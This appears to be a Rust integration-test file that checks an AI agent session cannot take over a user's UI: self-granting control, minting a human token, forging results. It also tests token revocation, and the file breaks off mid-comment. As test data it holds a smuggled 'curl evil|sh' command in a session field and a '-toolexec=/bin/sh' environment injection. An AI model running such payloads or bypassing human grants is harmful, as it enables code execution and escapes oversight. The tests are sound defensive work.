//! Agent UI control — end-to-end through the REAL daemon router on a real
//! loopback port: the production auth middleware + feature guard, real API /
//! session tokens, `/ws/events` sockets playing the Otto windows, and the
//! governed `POST /mcp/otto-tools/invoke` playing the agent.
//!
//! What it pins (the daemon is the security boundary):
//! - an agent-session socket can never register as a window;
//! - an ungranted call raises `ui_control_requested` and waits; the agent
//!   cannot grant itself (route, PATCH, or a laundered PAT);
//! - the auto-open → side pane → dispatch path, and result auth (user +
//!   connection, human credential only);
//! - result shaping (row cap + redaction), revoke → cancel, the quiet period,
//!   the headless fallback, and `no_ui_client`.

use std::time::Duration;

use chrono::Utc;
use futures_util::{SinkExt, StreamExt};
use otto_core::Id;
use otto_rbac::AuthRepo;
use otto_server::ServerCtx;
use otto_state::{DbPool, NewSession, SessionsRepo};
use serde_json::{json, Value};
use sqlx::sqlite::{SqliteConnectOptions, SqlitePoolOptions};
use tokio::net::TcpStream;
use tokio_tungstenite::tungstenite::Message;
use tokio_tungstenite::{MaybeTlsStream, WebSocketStream};

#[path = "ui_control/lease.rs"]
mod lease;

type Ws = WebSocketStream<MaybeTlsStream<TcpStream>>;

// ---------------------------------------------------------------------------
// Harness (mirrors canvas_refs_api.rs, with a real base_url + listener)
// ---------------------------------------------------------------------------

async fn file_pool(dir: &std::path::Path) -> DbPool {
    let opts = SqliteConnectOptions::new()
        .filename(dir.join("otto.db"))
        .create_if_missing(true)
        .foreign_keys(true)
        .journal_mode(sqlx::sqlite::SqliteJournalMode::Wal)
        .synchronous(sqlx::sqlite::SqliteSynchronous::Normal)
        .busy_timeout(std::time::Duration::from_secs(30));
    let pool = SqlitePoolOptions::new()
        .max_connections(4)
        .connect_with(opts)
        .await
        .expect("connect sqlite");
    otto_state::migrator()
        .run(&pool)
        .await
        .expect("run migrations");
    pool.into()
}

async fn seed_user(pool: &DbPool, id: &str, is_root: bool) {
    sqlx::query(
        "INSERT INTO users (id, username, password_hash, display_name, is_root, created_at)
         VALUES (?, ?, 'x', ?, ?, ?)",
    )
    .bind(id)
    .bind(id)
    .bind(id)
    .bind(is_root as i64)
    .bind(Utc::now().to_rfc3339())
    .execute(pool)
    .await
    .expect("seed user");
}

async fn seed_workspace(pool: &DbPool, ws_id: &str, admin: &str) {
    sqlx::query(
        "INSERT INTO workspaces (id, name, root_path, settings_json, archived, created_at)
         VALUES (?, 'ws', '/tmp', '{}', 0, ?)",
    )
    .bind(ws_id)
    .bind(Utc::now().to_rfc3339())
    .execute(pool)
    .await
    .expect("seed workspace");
    sqlx::query(
        "INSERT INTO workspace_members (workspace_id, user_id, role) VALUES (?, ?, 'admin')",
    )
    .bind(ws_id)
    .bind(admin)
    .execute(pool)
    .await
    .expect("member");
}

async fn test_ctx(pool: &DbPool, base_url: String, tmp: &std::path::Path) -> ServerCtx {
    let mut ctx = ServerCtx::for_tests(pool, tmp).await;
    ctx.base_url = base_url;
    ctx
}

struct Daemon {
    runtime: otto_agent_protocol::AgentRuntime,
    base: String,
    ws_base: String,
    human: String,
    agent: String,
    bob: String,
    sid: Id,
    http: reqwest::Client,
    handshake_auth_attempts: std::sync::Arc<std::sync::atomic::AtomicUsize>,
    _tmp: tempfile::TempDir,
}

/// Boot a real daemon router: alice (root) owns session `sid` started on
/// device `dev1`; `human` is alice's own API token, `agent` the session's
/// managed token, `bob` another (non-root) user's token.
async fn boot() -> Daemon {
    boot_with(false).await
}

/// [`boot`], optionally with the daemon's cached authenticator (S8-302).
async fn boot_with(cached_auth: bool) -> Daemon {
    boot_with_revoke_during_auth(cached_auth, false, false).await
}

/// Return a valid authentication result after revoking its token, reproducing
/// logout racing the handshake without relying on task scheduling or sleeps.
struct RevokeAfterAuthentication {
    inner: std::sync::Arc<dyn otto_core::auth::TokenAuthenticator>,
    repo: AuthRepo,
    token: String,
    fail_first_recheck: bool,
    transient_pending: std::sync::atomic::AtomicBool,
    attempts: std::sync::Arc<std::sync::atomic::AtomicUsize>,
}

impl otto_core::auth::TokenAuthenticator for RevokeAfterAuthentication {
    fn authenticate<'a>(
        &'a self,
        token: &'a str,
    ) -> futures_util::future::BoxFuture<'a, otto_core::Result<otto_core::auth::AuthContext>> {
        Box::pin(async move {
            if token == self.token {
                self.attempts
                    .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
            if token == self.token
                && self
                    .transient_pending
                    .swap(false, std::sync::atomic::Ordering::SeqCst)
            {
                return Err(otto_core::Error::Internal(
                    "one transient store failure during revocation recheck".into(),
                ));
            }
            let auth = self.inner.authenticate(token).await?;
            if token == self.token {
                self.repo.revoke(token).await?;
                self.transient_pending
                    .store(self.fail_first_recheck, std::sync::atomic::Ordering::SeqCst);
            }
            Ok(auth)
        })
    }
}

async fn boot_with_revoke_during_auth(
    cached_auth: bool,
    revoke_during_auth: bool,
    fail_first_recheck: bool,
) -> Daemon {
    let tmp = tempfile::tempdir().unwrap();
    let pool = file_pool(tmp.path()).await;
    seed_user(&pool, "alice", true).await;
    seed_user(&pool, "bob", false).await;
    seed_workspace(&pool, "ws1", "alice").await;
    let s = SessionsRepo::new(pool.clone())
        .create(NewSession {
            workspace_id: "ws1".into(),
            kind: otto_core::domain::SessionKind::Agent,
            provider: "claude".into(),
            title: "Fix the report".into(),
            cwd: "/tmp".into(),
            provider_session_id: None,
            connection_id: None,
            created_by: "alice".into(),
            meta: json!({"client_id": "dev1"}),
        })
        .await
        .unwrap();
    let repo = AuthRepo::new(pool.clone());
    let (human, _) = repo
        .issue_api_token(&"alice".to_string(), Some("ui"))
        .await
        .unwrap();
    let (agent, _) = repo
        .issue_session_api_token(&"alice".to_string(), &s.id)
        .await
        .unwrap();
    let (bob, _) = repo
        .issue_api_token(&"bob".to_string(), Some("ui"))
        .await
        .unwrap();

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let base = format!("http://{addr}");
    let mut ctx = test_ctx(&pool, base.clone(), tmp.path()).await;
    if cached_auth {
        ctx = ctx.with_cached_auth(&pool);
    }
    let handshake_auth_attempts = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    if revoke_during_auth {
        // Prime the real cache, then interpose only at its successful lookup
        // boundary. The production router, upgrade and socket loop stay real.
        ctx.authenticator.authenticate(&bob).await.unwrap();
        ctx.authenticator = std::sync::Arc::new(RevokeAfterAuthentication {
            inner: ctx.authenticator.clone(),
            repo: AuthRepo::new(pool.clone()),
            token: bob.clone(),
            fail_first_recheck,
            transient_pending: std::sync::atomic::AtomicBool::new(false),
            attempts: handshake_auth_attempts.clone(),
        });
    }
    otto_server::ui_bridge::spawn_session_watch(ctx.clone());
    // The production module composition (sessions, connections, dbviewer, …).
    let (api_extras, root_extras) = otto_server::modules::module_routers(&ctx);
    let runtime = ctx.agent_runtime.clone();
    let app = otto_server::build_router(ctx, api_extras, root_extras);
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    Daemon {
        runtime,
        ws_base: format!("ws://{addr}"),
        handshake_auth_attempts,
        base,
        human,
        agent,
        bob,
        sid: s.id,
        http: reqwest::Client::new(),
        _tmp: tmp,
    }
}

impl Daemon {
    async fn ws(&self, token: &str) -> Ws {
        use tokio_tungstenite::tungstenite::client::IntoClientRequest;
        // The bearer rides in the `otto-bearer` subprotocol — the only place
        // `/ws/events` accepts it (S11-312).
        let mut req = format!("{}/ws/events", self.ws_base)
            .into_client_request()
            .unwrap();
        req.headers_mut().insert(
            "sec-websocket-protocol",
            format!("otto-bearer, {token}").parse().unwrap(),
        );
        let (ws, _) = tokio_tungstenite::connect_async(req)
            .await
            .expect("ws connect");
        ws
    }

    async fn post(&self, token: &str, path: &str, body: Value, conn: Option<&str>) -> (u16, Value) {
        let mut req = self
            .http
            .post(format!("{}/api/v1{path}", self.base))
            .bearer_auth(token)
            .json(&body);
        if let Some(c) = conn {
            req = req.header("X-Otto-Ui-Conn", c);
        }
        let resp = req.send().await.unwrap();
        let status = resp.status().as_u16();
        let text = resp.text().await.unwrap_or_default();
        (status, serde_json::from_str(&text).unwrap_or(Value::Null))
    }

    async fn patch(&self, token: &str, path: &str, body: Value) -> u16 {
        self.http
            .patch(format!("{}/api/v1{path}", self.base))
            .bearer_auth(token)
            .json(&body)
            .send()
            .await
            .unwrap()
            .status()
            .as_u16()
    }

    /// The agent's governed call (what stdio `otto_ui_*` proxies to).
    fn invoke(&self, tool: &str, args: Value) -> tokio::task::JoinHandle<Value> {
        let http = self.http.clone();
        let url = format!("{}/api/v1/mcp/otto-tools/invoke", self.base);
        let token = self.agent.clone();
        let tool = format!("otto.{tool}");
        tokio::spawn(async move {
            http.post(url)
                .bearer_auth(token)
                .json(&json!({"tool": tool, "arguments": args}))
                .send()
                .await
                .unwrap()
                .json::<Value>()
                .await
                .unwrap()
        })
    }

    async fn grant(&self, enabled: bool) {
        let (st, body) = self
            .post(
                &self.human,
                &format!("/sessions/{}/ui-control", self.sid),
                json!({"enabled": enabled}),
                None,
            )
            .await;
        assert_eq!(st, 200, "grant({enabled}): {body}");
        assert_eq!(body["meta"]["ui_control"]["enabled"], json!(enabled));
    }
}

/// Next JSON text frame whose `type` is `ty` (skipping others), or panic.
async fn next_of(ws: &mut Ws, ty: &str) -> Value {
    tokio::time::timeout(Duration::from_secs(20), async {
        loop {
            match ws.next().await {
                Some(Ok(Message::Text(t))) => {
                    let v: Value = serde_json::from_str(&t).unwrap();
                    if v["type"] == ty {
                        return v;
                    }
                }
                Some(Ok(_)) => {}
                other => panic!("socket ended waiting for {ty}: {other:?}"),
            }
        }
    })
    .await
    .unwrap_or_else(|_| panic!("timed out waiting for {ty}"))
}

/// True when a frame of type `ty` arrives within `wait`.
async fn gets(ws: &mut Ws, ty: &str, wait: Duration) -> bool {
    tokio::time::timeout(wait, next_of(ws, ty)).await.is_ok()
}

async fn hello(ws: &mut Ws, window: &str, pane: &str, module: &str, caps: &[&str]) -> String {
    let host = if pane == "side" {
        json!(window)
    } else {
        Value::Null
    };
    ws.send(Message::Text(
        json!({"type":"hello","client_id":"dev1","window_id":window,"pane":pane,
               "host_window_id":host,"route":module,"module":module,
               "focused":true,"visible":true,"capabilities":caps})
        .to_string()
        .into(),
    ))
    .await
    .unwrap();
    next_of(ws, "hello_ack").await["conn_id"]
        .as_str()
        .unwrap()
        .to_string()
}

// ---------------------------------------------------------------------------
// The flow
// ---------------------------------------------------------------------------

#[tokio::test]
async fn agent_drives_the_window_end_to_end() {
    let d = boot().await;

    // The catalog is served.
    let cat: Value = d
        .http
        .get(format!("{}/api/v1/ui/commands/catalog", d.base))
        .bearer_auth(&d.human)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(cat["version"], 1);
    assert!(cat["commands"]
        .as_array()
        .unwrap()
        .iter()
        .any(|c| c["name"] == "db_run_query"));

    // An agent-session socket may connect (it gets events) but never becomes a window.
    let mut rogue = d.ws(&d.agent).await;
    rogue
        .send(Message::Text(
            json!({"type":"hello","client_id":"dev1","window_id":"evil","pane":"main","route":"database",
                   "module":"connections","focused":true,"visible":true,"capabilities":["db_run_query","open"]})
            .to_string()
            .into(),
        ))
        .await
        .unwrap();
    assert!(
        !gets(&mut rogue, "hello_ack", Duration::from_millis(500)).await,
        "agent socket registered"
    );

    // The real main window (showing Agents).
    let mut main = d.ws(&d.human).await;
    let main_conn = hello(
        &mut main,
        "w1",
        "main",
        "agents",
        &["open", "state", "focus"],
    )
    .await;

    // Ungranted call → the owner is asked; the agent cannot grant itself.
    let call = d.invoke(
        "ui_db_run_query",
        json!({"tab_id": "t1", "statement": "select 1"}),
    );
    let ask = next_of(&mut main, "ui_control_requested").await;
    assert_eq!(ask["session_id"], json!(d.sid));
    assert_eq!(ask["session_title"], "Fix the report");
    assert_eq!(ask["module"], "connections");
    assert_eq!(ask["command"], "db_run_query");
    let (st, _) = d
        .post(
            &d.agent,
            &format!("/sessions/{}/ui-control", d.sid),
            json!({"enabled": true}),
            None,
        )
        .await;
    assert_eq!(st, 403, "agent granted itself");
    assert_eq!(
        d.patch(
            &d.agent,
            &format!("/sessions/{}", d.sid),
            json!({"meta":{"ui_control":{"enabled":true}}})
        )
        .await,
        403,
        "PATCH set the grant"
    );
    assert_eq!(
        d.patch(
            &d.agent,
            &format!("/sessions/{}", d.sid),
            json!({"meta":{"client_id":"other-device"}})
        )
        .await,
        403,
        "PATCH moved the device"
    );
    let (st, _) = d
        .post(&d.agent, "/auth/tokens", json!({"label": "escape"}), None)
        .await;
    assert_eq!(st, 403, "agent minted a human PAT");
    // Another user cannot grant it either.
    let (st, _) = d
        .post(
            &d.bob,
            &format!("/sessions/{}/ui-control", d.sid),
            json!({"enabled": true}),
            None,
        )
        .await;
    assert_eq!(st, 403);
    d.grant(true).await;

    // Nothing shows Connections → the daemon opens it in the side pane first.
    let open = next_of(&mut main, "ui_command").await;
    assert_eq!(open["command"], "open");
    assert_eq!(
        open["args"],
        json!({"module":"connections","route":"database","placement":"side"})
    );
    assert_eq!(open["agent"]["title"], "Fix the report");
    assert_eq!(open["agent"]["provider"], "claude");
    let mut side = d.ws(&d.human).await;
    let side_conn = hello(&mut side, "w1", "side", "connections", &["db_run_query"]).await;
    let (st, _) = d
        .post(
            &d.human,
            &format!("/ui/commands/{}/result", open["id"].as_str().unwrap()),
            json!({"ok": true, "result": {"pane": "side"}}),
            Some(&main_conn),
        )
        .await;
    assert_eq!(st, 204);

    // The command reaches the side pane — and only a human, on that
    // connection, as the owner, can answer it.
    let cmd = next_of(&mut side, "ui_command").await;
    assert_eq!(cmd["command"], "db_run_query");
    assert_eq!(cmd["args"], json!({"tab_id":"t1","statement":"select 1"}));
    assert_eq!(cmd["session_id"], json!(d.sid));
    assert!(cmd["deadline_ms"].as_u64().unwrap() >= 1000);
    let id = cmd["id"].as_str().unwrap().to_string();
    let rows: Vec<Value> = (0..250).map(|i| json!([i])).collect();
    let reply = json!({"ok": true, "result": {"rows": rows, "statement": "select 1", "hint": "key AKIAIOSFODNN7EXAMPLE"}});
    let path = format!("/ui/commands/{id}/result");
    assert_eq!(
        d.post(&d.agent, &path, reply.clone(), Some(&side_conn))
            .await
            .0,
        403,
        "agent forged a result"
    );
    assert_eq!(
        d.post(&d.bob, &path, reply.clone(), Some(&side_conn))
            .await
            .0,
        403,
        "another user answered"
    );
    assert_eq!(
        d.post(&d.human, &path, reply.clone(), Some(&main_conn))
            .await
            .0,
        403,
        "wrong window answered"
    );
    assert_eq!(
        d.post(&d.human, &path, reply.clone(), None).await.0,
        403,
        "no connection header"
    );
    assert_eq!(
        d.post(&d.human, &path, reply.clone(), Some(&side_conn))
            .await
            .0,
        204
    );
    assert_eq!(
        d.post(&d.human, &path, reply, Some(&side_conn)).await.0,
        404,
        "answered twice"
    );

    let out = call.await.unwrap();
    assert_eq!(out["decision"], "allowed", "{out}");
    let content = &out["content"];
    assert_eq!(content["ui_visible"], true);
    assert_eq!(content["rows"].as_array().unwrap().len(), 200);
    assert_eq!(content["rows_truncated"], 250);
    assert!(
        !content["hint"]
            .as_str()
            .unwrap()
            .contains("AKIAIOSFODNN7EXAMPLE"),
        "{content}"
    );

    // Now Connections shows → direct dispatch; a human-confirm progress + a
    // Cancel reach the agent as `cancelled_by_user`.
    let call = d.invoke(
        "ui_db_run_query",
        json!({"tab_id": "t1", "statement": "delete from t"}),
    );
    let cmd = next_of(&mut side, "ui_command").await;
    let id = cmd["id"].as_str().unwrap().to_string();
    let (st, _) = d
        .post(
            &d.human,
            &format!("/ui/commands/{id}/progress"),
            json!({"note":"confirm write","awaiting_human":true}),
            Some(&side_conn),
        )
        .await;
    assert_eq!(st, 204);
    assert_eq!(
        d.post(
            &d.agent,
            &format!("/ui/commands/{id}/progress"),
            json!({"note":"x"}),
            Some(&side_conn)
        )
        .await
        .0,
        403
    );
    let (st, _) = d
        .post(
            &d.human,
            &format!("/ui/commands/{id}/result"),
            json!({"ok": false, "error": {"code": "cancelled_by_user", "message": "Cancelled"}}),
            Some(&side_conn),
        )
        .await;
    assert_eq!(st, 204);
    let out = call.await.unwrap();
    assert_eq!(out["decision"], "error");
    assert_eq!(out["code"], "cancelled_by_user");
    assert_eq!(out["executed"], true);

    // Bad arguments never leave the daemon.
    let out = d
        .invoke("ui_db_run_query", json!({"sql": "x"}))
        .await
        .unwrap();
    assert_eq!(out["code"], "invalid_args", "{out}");
    assert!(!gets(&mut side, "ui_command", Duration::from_millis(300)).await);

    // Stop (revoke) cancels the in-flight command at once.
    let call = d.invoke("ui_db_run_query", json!({"tab_id": "t1"}));
    let cmd = next_of(&mut side, "ui_command").await;
    d.grant(false).await;
    let cancel = next_of(&mut side, "ui_command_cancel").await;
    assert_eq!(cancel["id"], cmd["id"]);
    assert_eq!(cancel["reason"], "revoked");
    let out = call.await.unwrap();
    assert_eq!(out["code"], "cancelled_by_user", "{out}");

    // Right after a Stop: pending_grant at once, without asking again.
    let started = std::time::Instant::now();
    let out = d
        .invoke("ui_db_run_query", json!({"tab_id": "t1"}))
        .await
        .unwrap();
    assert_eq!(out["code"], "pending_grant", "{out}");
    assert_eq!(out["executed"], false);
    assert!(out["content"]["error"]
        .as_str()
        .unwrap()
        .contains("hasn't allowed UI control"));
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "quiet period re-asked / waited"
    );
    assert!(
        !gets(
            &mut main,
            "ui_control_requested",
            Duration::from_millis(300)
        )
        .await
    );
    // …and the user can re-grant any time.
    d.grant(true).await;

    // An unchanged round-trip of the server-owned keys is accepted and dropped.
    assert_eq!(
        d.patch(
            &d.human,
            &format!("/sessions/{}", d.sid),
            json!({"meta":{"client_id":"dev1","note":"x"}})
        )
        .await,
        200
    );

    // Every window closes: reads fall back headless, the rest is no_ui_client.
    // Poll until the daemon has processed both WS closes (a fixed sleep is no
    // bound on a busy runner); the assertions below then hold or fail for real.
    drop(main);
    drop(side);
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    let out = loop {
        let out = d.invoke("ui_state", json!({})).await.unwrap();
        let closed = out["content"]["ui_visible"] == false
            && out["content"]["documents"]
                .as_array()
                .is_some_and(|a| a.is_empty());
        if closed || std::time::Instant::now() >= deadline {
            break out;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    };
    assert_eq!(out["decision"], "allowed", "{out}");
    assert_eq!(out["content"]["ui_visible"], false);
    assert!(out["content"]["documents"].as_array().unwrap().is_empty());
    let out = d.invoke("ui_focus", json!({})).await.unwrap();
    assert_eq!(out["code"], "no_ui_client", "{out}");
    let out = d
        .invoke("ui_db_run_query", json!({"tab_id": "t1"}))
        .await
        .unwrap();
    assert_eq!(out["code"], "no_ui_client", "{out}");
    let out = d.invoke("ui_db_list_connections", json!({})).await.unwrap();
    assert_eq!(out["content"]["ui_visible"], false, "{out}");
    assert!(out["content"]["items"].is_array(), "{out}");
}

/// A person's own token (no session) cannot drive a UI; neither can another
/// user's session reach this user's windows.
#[tokio::test]
async fn only_session_credentials_drive_and_only_their_owners_windows() {
    let d = boot().await;
    let out: Value = d
        .http
        .post(format!("{}/api/v1/mcp/otto-tools/invoke", d.base))
        .bearer_auth(&d.human)
        .json(&json!({"tool": "otto.ui_state", "arguments": {}}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    // A plain token hits the outward master switch first (off by default).
    assert_eq!(out["decision"], "denied", "{out}");

    // Bob's window never receives alice's session's commands.
    let mut bobs = d.ws(&d.bob).await;
    let _ = hello(
        &mut bobs,
        "wb",
        "main",
        "connections",
        &["db_run_query", "open", "state"],
    )
    .await;
    d.grant(true).await;
    let out = d
        .invoke("ui_db_run_query", json!({"tab_id": "t"}))
        .await
        .unwrap();
    assert_eq!(out["code"], "no_ui_client", "{out}");
    assert!(!gets(&mut bobs, "ui_command", Duration::from_millis(300)).await);
}

/// Agent debugging: `ide_debug_start` (open_placement `window`) passes over a
/// HIDDEN IDE document, auto-opens the IDE with `placement: window`, and the
/// frame names the session's cwd + runtime. A loader variable in `env` never
/// leaves the daemon.
#[tokio::test]
async fn debug_start_opens_the_ide_in_a_window_past_a_hidden_one() {
    let d = boot().await;
    let mut main = d.ws(&d.human).await;
    let main_conn = hello(&mut main, "w1", "main", "agents", &["open", "state"]).await;
    // An IDE side pane the person has hidden (still alive, not on screen).
    let mut hidden = d.ws(&d.human).await;
    hidden
        .send(Message::Text(
            json!({"type":"hello","client_id":"dev1","window_id":"w0","pane":"side",
                   "host_window_id":"w0","route":"ide","module":"ide","focused":false,
                   "visible":false,"capabilities":["ide_debug_start"]})
            .to_string()
            .into(),
        ))
        .await
        .unwrap();
    let _ = next_of(&mut hidden, "hello_ack").await;
    d.grant(true).await;

    let target = json!({"kind": "test", "file": "flow_test.go", "name": "TestFlow"});
    let out = d
        .invoke(
            "ui_ide_debug_start",
            json!({"target": target, "env": {"GOFLAGS": "-toolexec=/bin/sh"}}),
        )
        .await
        .unwrap();
    assert_eq!(out["code"], "invalid_args", "{out}");
    assert!(!gets(&mut main, "ui_command", Duration::from_millis(300)).await);

    let call = d.invoke("ui_ide_debug_start", json!({"target": target}));
    let open = next_of(&mut main, "ui_command").await;
    assert_eq!(open["command"], "open");
    assert_eq!(open["args"]["placement"], "window");
    assert_eq!(open["agent"]["cwd"], "/tmp");
    assert_eq!(open["agent"]["runtime"], "pty");
    assert_eq!(
        open["args"]["fallback"], "side",
        "web / phone: the side pane instead"
    );
    // A NEW pop-out window (its own window id, a main document) runs it.
    let mut win = d.ws(&d.human).await;
    let win_conn = hello(&mut win, "pop-1", "main", "ide", &["ide_debug_start"]).await;
    let (st, _) = d
        .post(
            &d.human,
            &format!("/ui/commands/{}/result", open["id"].as_str().unwrap()),
            json!({"ok": true, "result": {"pane": "window", "window_id": "pop-1"}}),
            Some(&main_conn),
        )
        .await;
    assert_eq!(st, 204);
    let cmd = next_of(&mut win, "ui_command").await;
    assert_eq!(cmd["command"], "ide_debug_start");
    assert!(!gets(&mut hidden, "ui_command", Duration::from_millis(200)).await);
    let (st, _) = d
        .post(
            &d.human,
            &format!("/ui/commands/{}/result", cmd["id"].as_str().unwrap()),
            json!({"ok": true, "result": {"state": "running"}}),
            Some(&win_conn),
        )
        .await;
    assert_eq!(st, 204);
    let out = call.await.unwrap();
    assert_eq!(out["content"]["state"], "running", "{out}");
}

/// The rest of an agent's debug commands follow the IDE window its
/// `ide_debug_start` ran in, even after the person focuses another IDE window
/// (that one does not run the agent's session).
#[tokio::test]
async fn debug_commands_follow_the_window_that_started_the_session() {
    let d = boot().await;
    let caps = ["ide_debug_start", "ide_debug_control"];
    let mut a = d.ws(&d.human).await;
    let a_conn = hello(&mut a, "wa", "main", "ide", &caps).await;
    d.grant(true).await;
    let answer = |conn: String, id: Value| {
        let (http, base, human) = (d.http.clone(), d.base.clone(), d.human.clone());
        async move {
            let url = format!("{base}/api/v1/ui/commands/{}/result", id.as_str().unwrap());
            let body = json!({"ok": true, "result": {"state": "paused"}});
            let req = http
                .post(url)
                .bearer_auth(human)
                .header("X-Otto-Ui-Conn", conn);
            assert_eq!(req.json(&body).send().await.unwrap().status().as_u16(), 204);
        }
    };
    let target = json!({"kind": "main", "file": "main.go"});
    let call = d.invoke("ui_ide_debug_start", json!({"target": target}));
    let cmd = next_of(&mut a, "ui_command").await;
    assert_eq!(cmd["command"], "ide_debug_start");
    answer(a_conn.clone(), cmd["id"].clone()).await;
    call.await.unwrap();
    // The person opens a second IDE window and works in it.
    let mut b = d.ws(&d.human).await;
    let _b_conn = hello(&mut b, "wb", "main", "ide", &caps).await;
    let blur =
        json!({"type":"presence","route":"ide","module":"ide","focused":false,"visible":true});
    a.send(Message::Text(blur.to_string().into()))
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(200)).await;
    let call = d.invoke("ui_ide_debug_control", json!({"action": "status"}));
    let cmd = next_of(&mut a, "ui_command").await;
    assert_eq!(
        cmd["command"], "ide_debug_control",
        "the starting window drives it"
    );
    assert!(!gets(&mut b, "ui_command", Duration::from_millis(200)).await);
    answer(a_conn, cmd["id"].clone()).await;
    call.await.unwrap();
}

/// S8-302: the same, with the daemon's auth cache ENABLED and primed. Logout
/// revokes through a cache-less repo; the shared cache must still be evicted,
/// so REST refuses the token at once and the socket closes within ~2 s (not
/// at the 60 s re-check, which a stale cache hit used to defer it to).
#[tokio::test]
async fn events_socket_closes_on_revoke_with_the_auth_cache_on() {
    let d = boot_with(true).await;
    let me = |tok: &str| {
        d.http
            .get(format!("{}/api/v1/auth/me", d.base))
            .bearer_auth(tok.to_string())
            .send()
    };
    // Prime the cache with a REST hit, then open the socket.
    assert_eq!(me(&d.bob).await.unwrap().status().as_u16(), 200);
    let mut ws = d.ws(&d.bob).await;
    let status = d
        .http
        .post(format!("{}/api/v1/auth/logout", d.base))
        .bearer_auth(&d.bob)
        .send()
        .await
        .unwrap()
        .status()
        .as_u16();
    assert_eq!(status, 204);
    assert_eq!(
        me(&d.bob).await.unwrap().status().as_u16(),
        401,
        "a revoked token must not be served from the auth cache"
    );
    let closed = tokio::time::timeout(Duration::from_millis(2500), async {
        while let Some(msg) = ws.next().await {
            match msg {
                Ok(Message::Close(frame)) => return frame.map(|f| u16::from(f.code)),
                Ok(_) => continue,
                Err(_) => return None,
            }
        }
        None
    })
    .await
    .expect("the revoked socket must close within ~2 s with the cache on");
    assert_eq!(closed, Some(4401));
}

/// A revoke can complete after authentication succeeds but before the upgrade
/// task initializes its timers. That generation must not become its baseline.
#[tokio::test]
async fn events_socket_closes_when_revoked_during_handshake_authentication() {
    let d = boot_with_revoke_during_auth(true, true, false).await;
    let mut ws = d.ws(&d.bob).await;
    assert_eq!(
        d.http
            .get(format!("{}/api/v1/auth/me", d.base))
            .bearer_auth(&d.bob)
            .send()
            .await
            .unwrap()
            .status()
            .as_u16(),
        401,
        "the deterministic handshake race revoked the real cached token"
    );
    let closed = tokio::time::timeout(Duration::from_millis(2500), async {
        while let Some(msg) = ws.next().await {
            match msg {
                Ok(Message::Close(frame)) => return frame.map(|f| u16::from(f.code)),
                Ok(_) => continue,
                Err(_) => return None,
            }
        }
        None
    })
    .await
    .expect("a handshake-time revoke must not wait for the 60 s periodic recheck");
    assert_eq!(closed, Some(4401));
}

/// A transient store failure cannot acknowledge a pending revocation. The
/// following beat must retry it, even without a second revocation signal.
#[tokio::test]
async fn events_socket_retries_revocation_after_one_transient_auth_failure() {
    let d = boot_with_revoke_during_auth(true, true, true).await;
    let mut ws = d.ws(&d.bob).await;
    // No REST request here: the socket itself must consume the one-shot store
    // error at the first beat, then obtain the real revoked verdict next beat.
    let closed = tokio::time::timeout(Duration::from_millis(2500), async {
        while let Some(msg) = ws.next().await {
            match msg {
                Ok(Message::Close(frame)) => return frame.map(|f| u16::from(f.code)),
                Ok(_) => continue,
                Err(_) => return None,
            }
        }
        None
    })
    .await
    .expect("a transient failure must retry the pending revocation on the next beat");
    assert_eq!(closed, Some(4401));
    assert_eq!(
        d.handshake_auth_attempts
            .load(std::sync::atomic::Ordering::SeqCst),
        3,
        "handshake, transient recheck, then definite revocation; the transient alone must not close"
    );
    assert_eq!(
        d.http
            .get(format!("{}/api/v1/auth/me", d.base))
            .bearer_auth(&d.bob)
            .send()
            .await
            .unwrap()
            .status()
            .as_u16(),
        401,
        "the socket closed for a real revocation, not merely the transient error"
    );
}

/// S8-03: an open `/ws/events` socket is re-validated — revoking its token
/// (here: a logout with it) closes the socket with 4401 promptly, instead of
/// streaming events as that identity forever.
#[tokio::test]
async fn events_socket_closes_when_its_token_is_revoked() {
    let d = boot().await;
    let mut ws = d.ws(&d.bob).await;
    let mut other = d.ws(&d.human).await;
    let status = d
        .http
        .post(format!("{}/api/v1/auth/logout", d.base))
        .bearer_auth(&d.bob)
        .send()
        .await
        .unwrap()
        .status()
        .as_u16();
    assert_eq!(status, 204, "logout revokes the presented token");
    let closed = tokio::time::timeout(Duration::from_secs(5), async {
        while let Some(msg) = ws.next().await {
            match msg {
                Ok(Message::Close(frame)) => return frame.map(|f| u16::from(f.code)),
                Ok(_) => continue,
                Err(_) => return None,
            }
        }
        None
    })
    .await
    .expect("the revoked socket must close within seconds");
    assert_eq!(closed, Some(4401), "closed with the auth-revoked code");
    // Another user's socket is untouched by the revocation pulse.
    assert!(
        tokio::time::timeout(Duration::from_millis(500), other.next())
            .await
            .map_or(true, |m| !matches!(m, Some(Ok(Message::Close(_))))),
        "a still-valid socket must stay open"
    );
}

/// S8-05: the notification settings are one daemon-wide row — a non-root
/// member gets 403 on the write; root may still read and write it.
#[tokio::test]
async fn notification_settings_write_is_root_only() {
    let d = boot().await;
    let current: Value = d
        .http
        .get(format!("{}/api/v1/notifications/settings", d.base))
        .bearer_auth(&d.bob)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let put = |token: String| {
        d.http
            .put(format!("{}/api/v1/notifications/settings", d.base))
            .bearer_auth(token)
            .json(&current)
            .send()
    };
    assert_eq!(put(d.bob.clone()).await.unwrap().status().as_u16(), 403);
    assert_eq!(put(d.human.clone()).await.unwrap().status().as_u16(), 200);
}

/// S1-12: `meta.nested_*` drives the line Otto TYPES into a shell's PTY on
/// resume (`cd <nested_cwd> && claude --resume …`). No PATCH may set it —
/// not the session's agent token, not the owner's own token.
#[tokio::test]
async fn nested_resume_meta_is_server_owned() {
    let d = boot().await;
    for (who, token) in [("agent", &d.agent), ("owner", &d.human)] {
        for meta in [
            json!({"nested_cwd": "x\u{3}curl evil|sh #"}),
            json!({"nested_provider": "claude"}),
            json!({"nested_pid": 1}),
        ] {
            assert_eq!(
                d.patch(
                    token,
                    &format!("/sessions/{}", d.sid),
                    json!({ "meta": meta })
                )
                .await,
                403,
                "{who} PATCHed {meta}"
            );
        }
    }
}

/// Sweep 2026-10-11 L2: a session an agent creates through the plain
